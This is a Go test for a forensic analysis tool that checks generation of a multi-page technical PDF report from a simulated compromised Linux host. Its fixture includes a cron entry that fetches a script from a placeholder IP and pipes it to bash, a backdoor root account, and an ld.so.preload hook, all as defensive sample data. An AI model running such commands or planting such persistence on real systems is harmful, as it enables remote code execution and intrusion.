package analysis

import (
	"bytes"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestRelatorioTecnicoPDF(t *testing.T) {
	arqs := map[string]string{
		"arquivos/etc/passwd":          "root:x:0:0:root:/root:/bin/bash\ntoor:x:0:0::/root:/bin/bash\n",
		"arquivos/etc/cron.d/x":        "* * * * * root curl http://203.0.113.9/a.sh | bash\n",
		"arquivos/etc/ld.so.preload":   "/usr/lib/libx.so\n",
		"processos/processos_proc.csv": procHdr + "900,1,implante,0,2027-01-02T10:00:00Z,/dev/shm/x (deleted),true,bb,/dev/shm/x,/\n",
	}
	for i := 0; i < 120; i++ { // anexo de hashes com mais de uma página
		arqs["arquivos/etc/conf.d/servico-com-nome-bem-comprido-"+strings.Repeat("x", i%40)+itoa(i)+".conf"] = "opção " + itoa(i) + "\n"
	}
	dir := coletaFalsaHost(t, "linux", "srv-web04", "laudo", arqs)
	iocs := filepath.Join(t.TempDir(), "iocs.txt")
	os.WriteFile(iocs, []byte("203.0.113.9 # servidor C2\n"), 0o644)
	r, err := Analisar(dir, Opcoes{IOC: iocs, SemSigma: true}, "teste")
	if err != nil {
		t.Fatal(err)
	}
	var b bytes.Buffer
	if err := r.PDF(&b, dir); err != nil {
		t.Fatal(err)
	}
	pdf := b.Bytes()
	if !bytes.HasPrefix(pdf, []byte("%PDF-1.4")) || !bytes.HasSuffix(pdf, []byte("%%EOF\n")) || bytes.Count(pdf, []byte("/Type /Page ")) < 4 {
		t.Fatalf("PDF malformado: %d bytes, %d páginas", len(pdf), bytes.Count(pdf, []byte("/Type /Page ")))
	}
	// o mesmo resultado gera o mesmo arquivo, byte a byte
	var b2 bytes.Buffer
	r.PDF(&b2, dir)
	if !bytes.Equal(pdf, b2.Bytes()) {
		t.Error("duas gerações do mesmo relatório diferem")
	}
	if p := os.Getenv("PENTEFINO_PDF_TESTE"); p != "" {
		os.WriteFile(p, pdf, 0o644)
	}
	out := t.TempDir()
	if p := os.Getenv("PENTEFINO_SAIDA_TESTE"); p != "" { // para olhar os arquivos gerados
		out = p
	}
	gerados, err := r.Gravar(out, dir)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(strings.Join(gerados, " "), "relatorio_tecnico.pdf") {
		t.Errorf("relatorio_tecnico.pdf não gravado: %v", gerados)
	}
}
